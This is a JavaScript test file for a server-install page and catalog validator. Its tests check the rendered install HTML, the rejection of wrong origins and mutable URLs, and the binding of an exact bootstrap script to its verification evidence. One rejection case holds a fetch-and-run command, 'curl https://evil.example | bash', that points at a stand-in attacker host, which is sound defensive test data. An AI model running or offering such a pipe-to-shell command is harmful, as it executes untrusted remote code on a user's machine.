import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import { loadServerEntry } from "../scripts/server-downloads.mjs";
import { renderServerInstall, validateServerCatalog } from "../src/server-install.js";

const origin = "https://oc.enjoyapier.cloud";
const base = `${origin}/releases/personal/1.2.3/`;
const script = "#!/usr/bin/env bash\nexit 0\n";
const catalog = {
  schema: "oc.server-acquisition/1", status: "available", reason: null, version: "1.2.3",
  official_origin: origin, command: `curl -fsSL ${origin}/install.sh | bash`,
  installer: { url: `${base}contextoctopus-installer-1.2.3`, sha256: "a".repeat(64), size: 5120 },
  release: { url: `${base}contextoctopus-personal-1.2.3.tar.gz`, sha256: "b".repeat(64) },
  bootstrap: { sha256: createHash("sha256").update(script).digest("hex"), size: Buffer.byteLength(script) },
  cloud: { status: "coming-soon" },
};

test("Linux acquisition stays independent of native and Marketplace artifacts", async () => {
  const unavailable = await loadServerEntry();
  assert.equal(unavailable.catalog.command, null);
  assert.match(unavailable.script, /exit 1/);
  const html = renderServerInstall(catalog);
  assert.match(html, /Copy install command/);
  assert.match(html, /1\.2\.3/);
  assert.doesNotMatch(html, /\.exe|\.dmg|\.AppImage/);
  assert.match(html, /data-server-copy disabled/);
  assert.match(html, /<noscript><p>Select and copy/);
  assert.match(renderServerInstall(unavailable.catalog), /disabled/);
});

test("catalog rejects wrong origins, mutable files and success-shaped unavailable states", () => {
  for (const value of [
    { ...catalog, command: "curl https://evil.example | bash" },
    { ...catalog, installer: { ...catalog.installer, url: `${origin}/latest/installer` } },
    { ...catalog, release: { ...catalog.release, url: `${catalog.release.url}?token=private` } },
    { ...catalog, bootstrap: { ...catalog.bootstrap, size: -1 } },
    { ...catalog, status: "unavailable", reason: "missing" },
    { ...catalog, official_origin: "https://unknown.example" },
  ]) assert.throws(() => validateServerCatalog(value));
});

test("configured acquisition must bind the exact bootstrap and public verification evidence", async () => {
  const directory = await mkdtemp(join(tmpdir(), "oc-server-entry-"));
  try {
    await writeFile(join(directory, "catalog.json"), JSON.stringify(catalog));
    await writeFile(join(directory, "install.sh"), script);
    const proof = {
      publication: { ok: true, version: "1.2.3", artifact_count: 5, artifacts: [
        ...[catalog.installer, catalog.release].map((artifact) => ({
          ...artifact, redirected: false, immutable_cache: true,
        })), {}, {}, {},
      ] },
      images: { ok: true, access: "anonymous-exact-digest", image_count: 8,
        images: ["installer", "edge", "panel", "oc-app", "kanboard", "omnigent", "postgres", "work-automation"].map((name) => ({ name })) },
    };
    await writeFile(join(directory, "verification.json"), JSON.stringify(proof));
    assert.deepEqual((await loadServerEntry(directory)).catalog, catalog);
    await writeFile(join(directory, "install.sh"), `${script}echo changed\n`);
    await assert.rejects(loadServerEntry(directory), /bootstrap bytes/);
    await writeFile(join(directory, "install.sh"), script);
    proof.images.ok = false;
    await writeFile(join(directory, "verification.json"), JSON.stringify(proof));
    await assert.rejects(loadServerEntry(directory), /anonymous-image evidence/);
  } finally { await rm(directory, { recursive: true, force: true }); }
});
